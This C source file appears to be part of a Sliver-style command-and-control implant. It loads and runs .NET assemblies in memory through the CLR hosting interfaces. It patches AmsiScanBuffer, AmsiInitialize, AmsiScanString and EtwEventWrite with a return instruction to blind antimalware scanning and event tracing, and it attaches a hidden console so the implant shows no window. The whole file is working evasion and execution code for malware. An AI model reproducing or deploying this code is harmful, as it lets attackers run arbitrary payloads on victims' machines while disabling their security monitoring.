/* src/platform/win32/execasm.c - in-process .NET assembly execution (mirrors go-clr).
 *
 * CLRCreateInstance -> ICLRMetaHost -> GetRuntime(runtime) -> ICLRRuntimeInfo ->
 * GetInterface(CLSID_CorRuntimeHost, IID_ICorRuntimeHost) -> Start.
 * Per call: GetDefaultDomain -> AppDomain.Load_3(SAFEARRAY<byte>) -> Assembly.get_EntryPoint ->
 * MethodInfo.ToString() (to see whether it wants System.String[]) -> MethodInfo.Invoke_3.
 * Stdout/stderr are captured by replacing the process STDOUT/STDERR handles with pipes once
 * (the go-clr RedirectStdoutStderr approach); the pipe write ends stay open for the process
 * lifetime, so later invocations keep working.
 */
#if !defined(_WIN32)
#error "src/platform/win32/execasm.c must only be compiled for win32 targets"
#endif

#ifndef WIN32_LEAN_AND_MEAN
#define WIN32_LEAN_AND_MEAN
#endif
#include <windows.h>
#include <objbase.h>
#include <oleauto.h>

#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#include "sliver/execasm.h"
#include "sliver/log.h"

/* GUIDs from the NETFX SDK metahost.h / mscoree.h. */
static const CLSID g_clsid_clr_metahost = {0x9280188d, 0x0e8e, 0x4867,
                                           {0xb3, 0x0c, 0x7f, 0xa8, 0x38, 0x84, 0xe8, 0xde}};
static const IID g_iid_iclr_metahost = {0xD332DB9E, 0xB9B3, 0x4125,
                                        {0x82, 0x07, 0xA1, 0x48, 0x84, 0xF5, 0x32, 0x16}};
static const IID g_iid_iclr_runtimeinfo = {0xBD39D1D2, 0xBA2F, 0x486a,
                                           {0x89, 0xB0, 0xB4, 0xB0, 0xCB, 0x46, 0x68, 0x91}};
static const CLSID g_clsid_cor_runtime_host = {0xcb2f6723, 0xab3a, 0x11d2,
                                               {0x9c, 0x40, 0x00, 0xc0, 0x4f, 0xa3, 0x0a, 0x3e}};
static const IID g_iid_icor_runtime_host = {0xcb2f6722, 0xab3a, 0x11d2,
                                            {0x9c, 0x40, 0x00, 0xc0, 0x4f, 0xa3, 0x0a, 0x3e}};

typedef HRESULT(STDAPICALLTYPE *clr_create_instance_fn)(REFCLSID, REFIID, LPVOID *);
typedef HRESULT(STDMETHODCALLTYPE *meta_get_runtime_fn)(void *, LPCWSTR, REFIID, void **);
typedef HRESULT(STDMETHODCALLTYPE *rtinfo_get_interface_fn)(void *, REFCLSID, REFIID, void **);
typedef HRESULT(STDMETHODCALLTYPE *corhost_noarg_fn)(void *);
typedef HRESULT(STDMETHODCALLTYPE *corhost_get_domain_fn)(void *, void **);
typedef HRESULT(STDMETHODCALLTYPE *appdomain_load3_fn)(void *, SAFEARRAY *, void **);
typedef HRESULT(STDMETHODCALLTYPE *assembly_entrypoint_fn)(void *, void **);
typedef HRESULT(STDMETHODCALLTYPE *method_tostring_fn)(void *, BSTR *);
typedef HRESULT(STDMETHODCALLTYPE *method_invoke3_fn)(void *, VARIANT *, SAFEARRAY *, VARIANT *);
typedef ULONG(STDMETHODCALLTYPE *com_release_fn)(void *);

#define VTBL(o) (*(void ***)(o))

static LONG g_lock = 0;
static void *g_corhost = NULL;
static HANDLE g_out_r = NULL, g_out_w = NULL;
static HANDLE g_err_r = NULL, g_err_w = NULL;

static void lock_acquire(void) {
  while (InterlockedCompareExchange(&g_lock, 1, 0) != 0) {
    Sleep(1);
  }
}
static void lock_release(void) { InterlockedExchange(&g_lock, 0); }

static void set_err(sliver_buf_t *err, const char *msg) {
  if (err->len == 0) {
    (void)sliver_buf_append(err, msg, strlen(msg));
  }
}

static void com_release(void *obj) {
  if (obj != NULL) {
    com_release_fn fn = (com_release_fn)VTBL(obj)[2];
    (void)fn(obj);
  }
}

static void patch_ret(HMODULE mod, const char *name) {
  unsigned char *p = (unsigned char *)GetProcAddress(mod, name);
  DWORD old = 0;
  if (mod == NULL || p == NULL) {
    return;
  }
  if (*p == 0xC3) {
    return;
  }
  if (VirtualProtect(p, 1, PAGE_EXECUTE_READWRITE, &old)) {
    *p = 0xC3;
    (void)VirtualProtect(p, 1, old, &old);
    LOG_DEBUG("execasm: patched %s", name);
  }
}

static void patch_amsi(void) {
  HMODULE a = LoadLibraryA("amsi.dll");
  if (a == NULL) {
    return;
  }
  patch_ret(a, "AmsiScanBuffer");
  patch_ret(a, "AmsiInitialize");
  patch_ret(a, "AmsiScanString");
}

static void patch_etw(void) {
  HMODULE n = GetModuleHandleA("ntdll.dll");
  if (n == NULL) {
    n = LoadLibraryA("ntdll.dll");
  }
  if (n != NULL) {
    patch_ret(n, "EtwEventWrite");
  }
}

/* .NET Console only writes when the process has a console (go-clr: "if it doesn't there will be no
 * output to capture"). AllocConsole in a GUI-subsystem Release implant pops a console window for a
 * moment. Instead run a tiny hidden helper with its own console (CREATE_NEW_CONSOLE + SW_HIDE),
 * AttachConsole to it and terminate the helper; the console stays attached to us, invisible. */
static void ensure_hidden_console(void) {
  STARTUPINFOA si;
  PROCESS_INFORMATION pi;

  if (GetConsoleWindow() != 0) {
    return;
  }
  memset(&si, 0, sizeof(si));
  memset(&pi, 0, sizeof(pi));
  si.cb = sizeof(si);
  si.dwFlags = STARTF_USESHOWWINDOW;
  si.wShowWindow = SW_HIDE;
  {
    char cmd[] = "cmd.exe /c ping -n 120 127.0.0.1 >nul";
    if (CreateProcessA(NULL, cmd, NULL, NULL, FALSE, CREATE_NEW_CONSOLE, NULL, NULL, &si, &pi)) {
      Sleep(150);
      (void)AttachConsole(pi.dwProcessId);
      (void)TerminateProcess(pi.hProcess, 0);
      (void)CloseHandle(pi.hThread);
      (void)CloseHandle(pi.hProcess);
      if (GetConsoleWindow() != 0) {
        (void)ShowWindow(GetConsoleWindow(), SW_HIDE);
        return;
      }
    }
  }
  /* Fallback: allocate a console the go-clr way (may flash once). */
  (void)AllocConsole();
  if (GetConsoleWindow() != 0) {
    (void)ShowWindow(GetConsoleWindow(), SW_HIDE);
  }
}

/* Once: get ICorRuntimeHost, start it and redirect STDOUT/STDERR to pipes. */
static int ensure_clr(const char *runtime, sliver_buf_t *err) {
  HMODULE mscoree;
  clr_create_instance_fn create;
  void *meta = NULL;
  void *info = NULL;
  WCHAR ver[64];
  HRESULT hr;

  if (g_corhost != NULL) {
    return 0;
  }
  mscoree = LoadLibraryA("mscoree.dll");
  if (mscoree == NULL) {
    set_err(err, "execute-assembly: mscoree.dll is not available (no .NET Framework?)");
    return -1;
  }
  create = (clr_create_instance_fn)GetProcAddress(mscoree, "CLRCreateInstance");
  if (create == NULL) {
    set_err(err, "execute-assembly: CLRCreateInstance is not exported");
    return -1;
  }
  LOG_DEBUG("execasm: CLRCreateInstance at %p", (void *)create);
  hr = create(&g_clsid_clr_metahost, &g_iid_iclr_metahost, &meta);
  LOG_DEBUG("execasm: CLRCreateInstance hr=0x%08lx meta=%p", (unsigned long)hr, meta);
  if (FAILED(hr) || meta == NULL) {
    set_err(err, "execute-assembly: CLRCreateInstance failed");
    return -1;
  }
  if (runtime == NULL || runtime[0] == 0 || strcmp(runtime, "v4") == 0) {
    (void)wcscpy(ver, L"v4.0.30319");
  } else if (MultiByteToWideChar(CP_UTF8, 0, runtime, -1, ver, 64) <= 0) {
    (void)wcscpy(ver, L"v4.0.30319");
  }
  {
    meta_get_runtime_fn get_runtime = (meta_get_runtime_fn)VTBL(meta)[3];
    LOG_DEBUG("execasm: GetRuntime(%ls) fn=%p", ver, (void *)get_runtime);
    hr = get_runtime(meta, ver, &g_iid_iclr_runtimeinfo, &info);
    LOG_DEBUG("execasm: GetRuntime hr=0x%08lx info=%p", (unsigned long)hr, info);
  }
  if (FAILED(hr) || info == NULL) {
    set_err(err, "execute-assembly: the requested CLR runtime is not installed");
    com_release(meta);
    return -1;
  }
  {
    rtinfo_get_interface_fn get_iface = (rtinfo_get_interface_fn)VTBL(info)[9];
    LOG_DEBUG("execasm: GetInterface fn=%p", (void *)get_iface);
    hr = get_iface(info, &g_clsid_cor_runtime_host, &g_iid_icor_runtime_host, &g_corhost);
    LOG_DEBUG("execasm: GetInterface hr=0x%08lx host=%p", (unsigned long)hr, g_corhost);
  }
  com_release(info);
  com_release(meta);
  if (FAILED(hr) || g_corhost == NULL) {
    set_err(err, "execute-assembly: cannot get ICorRuntimeHost");
    g_corhost = NULL;
    return -1;
  }
  {
    corhost_noarg_fn start = (corhost_noarg_fn)VTBL(g_corhost)[10];
    LOG_DEBUG("execasm: ICorRuntimeHost::Start fn=%p", (void *)start);
    hr = start(g_corhost);
    LOG_DEBUG("execasm: Start hr=0x%08lx", (unsigned long)hr);
    if (FAILED(hr)) {
      set_err(err, "execute-assembly: ICorRuntimeHost::Start failed");
      com_release(g_corhost);
      g_corhost = NULL;
      return -1;
    }
  }

  /* Redirect STDOUT/STDERR to pipes (hidden console first: .NET Console needs one to write at all). */
  ensure_hidden_console();
  {
    SECURITY_ATTRIBUTES sa;
    memset(&sa, 0, sizeof(sa));
    sa.nLength = sizeof(sa);
    sa.bInheritHandle = FALSE;
    if (!CreatePipe(&g_out_r, &g_out_w, &sa, 1 << 20) ||
        !CreatePipe(&g_err_r, &g_err_w, &sa, 1 << 20)) {
      set_err(err, "execute-assembly: cannot create the output pipes");
      return -1;
    }
    (void)SetHandleInformation(g_out_r, HANDLE_FLAG_INHERIT, 0);
    (void)SetHandleInformation(g_err_r, HANDLE_FLAG_INHERIT, 0);
    (void)SetStdHandle(STD_OUTPUT_HANDLE, g_out_w);
    (void)SetStdHandle(STD_ERROR_HANDLE, g_err_w);
  }
  return 0;
}

static void drain_pipe(HANDLE h, sliver_buf_t *out) {
  DWORD avail = 0;
  DWORD got = 0;
  char buf[4096];
  while (h != NULL && PeekNamedPipe(h, NULL, 0, NULL, &avail, NULL) && avail > 0) {
    DWORD want = avail < (DWORD)sizeof(buf) ? avail : (DWORD)sizeof(buf);
    if (!ReadFile(h, buf, want, &got, NULL) || got == 0) {
      break;
    }
    (void)sliver_buf_append(out, buf, got);
  }
}

/* SAFEARRAY<byte> from Data (go-clr CreateSafeArray). */
static SAFEARRAY *make_bytes_array(const unsigned char *data, size_t len) {
  SAFEARRAYBOUND b;
  SAFEARRAY *a;
  void *p = NULL;

  b.cElements = (ULONG)len;
  b.lLbound = 0;
  a = SafeArrayCreate(VT_UI1, 1, &b);
  if (a == NULL) {
    return NULL;
  }
  if (SafeArrayAccessData(a, &p) == S_OK) {
    memcpy(p, data, len);
    (void)SafeArrayUnaccessData(a);
  }
  return a;
}

static BSTR to_bstr(const char *s) {
  int n = MultiByteToWideChar(CP_UTF8, 0, s, -1, NULL, 0);
  WCHAR *w;
  BSTR b;
  if (n <= 0) {
    return SysAllocString(L"");
  }
  w = (WCHAR *)malloc((size_t)n * sizeof(WCHAR));
  if (w == NULL) {
    return NULL;
  }
  (void)MultiByteToWideChar(CP_UTF8, 0, s, -1, w, n);
  b = SysAllocString(w);
  free(w);
  return b;
}

/* go-clr PrepareParameters: SAFEARRAY<VARIANT>(1) holding a VARIANT(VT_ARRAY|VT_BSTR). */
static SAFEARRAY *make_params(const char *const *args, size_t argc) {
  SAFEARRAYBOUND b;
  SAFEARRAY *strs;
  SAFEARRAY *outer;
  VARIANT v;
  size_t i;
  LONG idx = 0;

  b.cElements = (ULONG)argc;
  b.lLbound = 0;
  strs = SafeArrayCreate(VT_BSTR, 1, &b);
  if (strs == NULL) {
    return NULL;
  }
  for (i = 0; i < argc; ++i) {
    BSTR s = to_bstr(args[i] != NULL ? args[i] : "");
    LONG li = (LONG)i;
    if (s == NULL || SafeArrayPutElement(strs, &li, s) != S_OK) {
      if (s != NULL) {
        SysFreeString(s);
      }
      SafeArrayDestroy(strs);
      return NULL;
    }
    SysFreeString(s);
  }
  VariantInit(&v);
  v.vt = VT_ARRAY | VT_BSTR;
  v.parray = strs;
  b.cElements = 1;
  b.lLbound = 0;
  outer = SafeArrayCreate(VT_VARIANT, 1, &b);
  if (outer == NULL) {
    SafeArrayDestroy(strs);
    return NULL;
  }
  if (SafeArrayPutElement(outer, &idx, &v) != S_OK) {
    SafeArrayDestroy(outer);
    SafeArrayDestroy(strs);
    return NULL;
  }
  return outer;
}

int sliver_inproc_assembly_run(const unsigned char *data, size_t len, const char *const *args,
                               size_t argc, const char *runtime, int amsi_bypass,
                               int etw_bypass, sliver_buf_t *captured, sliver_buf_t *err) {
  void *domain = NULL;
  void *assembly = NULL;
  void *mi = NULL;
  SAFEARRAY *raw = NULL;
  SAFEARRAY *params = NULL;
  BSTR sig = NULL;
  VARIANT target;
  HRESULT hr;
  int need_params = 0;
  int result = 0;
  sliver_buf_t outb;
  sliver_buf_t errb;

  if (data == NULL || len == 0) {
    set_err(err, "execute-assembly: Data is required");
    return -1;
  }
  sliver_buf_init(&outb);
  sliver_buf_init(&errb);
  lock_acquire();
  if (amsi_bypass) {
    patch_amsi();
  }
  if (etw_bypass) {
    patch_etw();
  }
  if (ensure_clr(runtime, err) != 0) {
    lock_release();
    sliver_buf_free(&outb);
    sliver_buf_free(&errb);
    return -1;
  }

  LOG_DEBUG("execasm: GetDefaultDomain fn=%p", (void *)VTBL(g_corhost)[13]);
  hr = ((corhost_get_domain_fn)VTBL(g_corhost)[13])(g_corhost, &domain);
  LOG_DEBUG("execasm: GetDefaultDomain hr=0x%08lx domain=%p", (unsigned long)hr, domain);
  if (SUCCEEDED(hr) && domain != NULL) {
    /* go-clr: iu.QueryInterface(IID_AppDomain) - the default domain comes back as an IUnknown CCW
     * whose vtable is not the _AppDomain interface layout. */
    static const IID iid_appdomain = {0x05f696dc, 0x2b29, 0x3663,
                                      {0xad, 0x8b, 0xc4, 0x38, 0x9c, 0xf2, 0xa7, 0x13}};
    void *domain_if = NULL;
    HRESULT (STDMETHODCALLTYPE *qi)(void *, REFIID, void **) =
        (HRESULT (STDMETHODCALLTYPE *)(void *, REFIID, void **))VTBL(domain)[0];
    hr = qi(domain, &iid_appdomain, &domain_if);
    LOG_DEBUG("execasm: QI(IID_AppDomain) hr=0x%08lx iface=%p", (unsigned long)hr, domain_if);
    if (SUCCEEDED(hr) && domain_if != NULL) {
      com_release(domain);
      domain = domain_if;
    } else {
      set_err(err, "execute-assembly: QueryInterface(IID_AppDomain) failed");
      result = -1;
      goto done;
    }
  }
  if (FAILED(hr) || domain == NULL) {
    set_err(err, "execute-assembly: GetDefaultDomain failed");
    result = -1;
    goto done;
  }
  raw = make_bytes_array(data, len);
  if (raw == NULL) {
    set_err(err, "execute-assembly: cannot build the assembly SAFEARRAY");
    result = -1;
    goto done;
  }
  {
    void *fn = VTBL(domain)[45];
    MEMORY_BASIC_INFORMATION mbi;
    HMODULE mod = NULL;
    char modname[MAX_PATH];
    memset(&mbi, 0, sizeof(mbi));
    if (VirtualQuery(fn, &mbi, sizeof(mbi)) != 0) {
      if (GetModuleHandleExA(GET_MODULE_HANDLE_EX_FLAG_FROM_ADDRESS |
                                 GET_MODULE_HANDLE_EX_FLAG_UNCHANGED_REFCOUNT,
                             (LPCSTR)fn, &mod) != 0 && mod != NULL) {
        GetModuleFileNameA(mod, modname, sizeof(modname));
        LOG_DEBUG("execasm: Load_3 fn=%p protect=0x%lx module=%s raw=%p", fn,
                  (unsigned long)mbi.Protect, modname, (void *)raw);
      } else {
        LOG_DEBUG("execasm: Load_3 fn=%p protect=0x%lx module=(none) type=0x%lx raw=%p", fn,
                  (unsigned long)mbi.Protect, (unsigned long)mbi.Type, (void *)raw);
      }
    } else {
      LOG_DEBUG("execasm: Load_3 fn=%p (VirtualQuery failed) raw=%p", fn, (void *)raw);
    }
    if ((mbi.Protect & (PAGE_EXECUTE | PAGE_EXECUTE_READ | PAGE_EXECUTE_READWRITE |
                        PAGE_EXECUTE_WRITECOPY)) == 0) {
      set_err(err, "execute-assembly: the AppDomain vtable entry is not executable (wrong CLR CCW "
                   "layout?)");
      result = -1;
      goto done;
    }
  }
  hr = ((appdomain_load3_fn)VTBL(domain)[45])(domain, raw, &assembly);
  LOG_DEBUG("execasm: Load_3 hr=0x%08lx assembly=%p", (unsigned long)hr, assembly);
  if (FAILED(hr) || assembly == NULL) {
    set_err(err, "execute-assembly: AppDomain.Load(byte[]) failed (not a managed assembly?)");
    result = -1;
    goto done;
  }
  LOG_DEBUG("execasm: get_EntryPoint fn=%p", (void *)VTBL(assembly)[16]);
  hr = ((assembly_entrypoint_fn)VTBL(assembly)[16])(assembly, &mi);
  LOG_DEBUG("execasm: get_EntryPoint hr=0x%08lx mi=%p", (unsigned long)hr, mi);
  if (FAILED(hr) || mi == NULL) {
    set_err(err, "execute-assembly: the assembly has no entry point (Main)");
    result = -1;
    goto done;
  }
  LOG_DEBUG("execasm: MethodInfo.ToString fn=%p", (void *)VTBL(mi)[7]);
  hr = ((method_tostring_fn)VTBL(mi)[7])(mi, &sig);
  LOG_DEBUG("execasm: ToString hr=0x%08lx sig=%ls", (unsigned long)hr, sig != NULL ? sig : L"(null)");
  if (SUCCEEDED(hr) && sig != NULL && wcsstr(sig, L"System.String[]") != NULL) {
    need_params = 1;
  }
  if (need_params) {
    params = make_params(args, argc);
    if (params == NULL) {
      set_err(err, "execute-assembly: cannot build the arguments array");
      result = -1;
      goto done;
    }
  }
  VariantInit(&target);
  target.vt = VT_NULL;
  LOG_DEBUG("execasm: Invoke_3 fn=%p params=%p", (void *)VTBL(mi)[37], (void *)params);
  hr = ((method_invoke3_fn)VTBL(mi)[37])(mi, &target, params, NULL);
  LOG_DEBUG("execasm: Invoke_3 hr=0x%08lx", (unsigned long)hr);
  if (FAILED(hr)) {
    LOG_WARN("execute-assembly: MethodInfo.Invoke failed hr=0x%08lx", (unsigned long)hr);
  }

  /* Wait for the .NET console writers to flush, then collect the pipes. */
  LOG_DEBUG("execasm: drain start");
  {
    int quiet = 0;
    int i;
    for (i = 0; i < 60 && quiet < 5; ++i) {
      size_t before = outb.len + errb.len;
      drain_pipe(g_out_r, &outb);
      drain_pipe(g_err_r, &errb);
      if (outb.len + errb.len == before) {
        ++quiet;
      } else {
        quiet = 0;
      }
      Sleep(5);
    }
  }

  LOG_DEBUG("execasm: drain done out=%u err=%u", (unsigned)outb.len, (unsigned)errb.len);
  if (outb.len > 0) {
    (void)sliver_buf_append(captured, outb.data, outb.len);
  }
  (void)sliver_buf_append(captured, "\n", 1);
  if (errb.len > 0) {
    (void)sliver_buf_append(captured, errb.data, errb.len);
  }

done:
  if (sig != NULL) {
    SysFreeString(sig);
  }
  if (params != NULL) {
    /* params is a SAFEARRAY<VARIANT>(1) holding one VARIANT(VT_ARRAY|VT_BSTR). VariantClear on that
     * variant frees the inner SAFEARRAY together with its BSTRs; destroying it a second time is a
     * double free (the implant died right after Invoke_3 because of this). */
    VARIANT v;
    VariantInit(&v);
    if (SafeArrayGetElement(params, &(LONG){0}, &v) == S_OK) {
      VariantClear(&v);
    }
    SafeArrayDestroy(params);
  }
  if (raw != NULL) {
    SafeArrayDestroy(raw);
  }
  if (mi != NULL) {
    com_release(mi);
  }
  if (assembly != NULL) {
    com_release(assembly);
  }
  if (domain != NULL) {
    com_release(domain);
  }
  lock_release();
  sliver_buf_free(&outb);
  sliver_buf_free(&errb);
  return result;
}
